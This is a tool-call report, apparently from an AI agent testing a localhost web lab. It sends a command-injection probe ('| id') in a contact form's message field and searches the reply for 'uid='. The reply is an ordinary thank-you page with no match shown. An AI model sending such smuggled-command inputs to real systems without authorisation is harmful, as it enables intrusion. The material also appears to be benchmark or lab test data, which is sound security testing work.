# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Call ID**: 3EOZxLBeo1RFEVCVPjz6a6Blarz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: uid=
method: POST
post-params: name=test&email=test@test.com&message=| id
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32812/contact.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32812/contact.php)
[info] request packet (297 bytes):
POST /contact.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 46

name=test&email=test%40test.com&message=%7C+id
[info] remote 127.0.0.1:32812 is open
[info] dns: 284ns, connect: 162.672µs, server: 1.206492ms, total: 1.747877ms
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] request packet [size:297] saved to /home/djx/yakit-projects/temp/http-request-2707694735.txt
[info] response packet [size:959] saved to /home/djx/yakit-projects/temp/http-response-2507731068.txt
[info] response packet (959 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Fri, 29 May 2026 10:50:22 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 770

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
        <p>Thanks for contacting us, we will be in touch with you shortly.</p>    </div>
</body>
</html>


[info] searching keyword pattern: uid=
``````````

## STDERR

(empty)
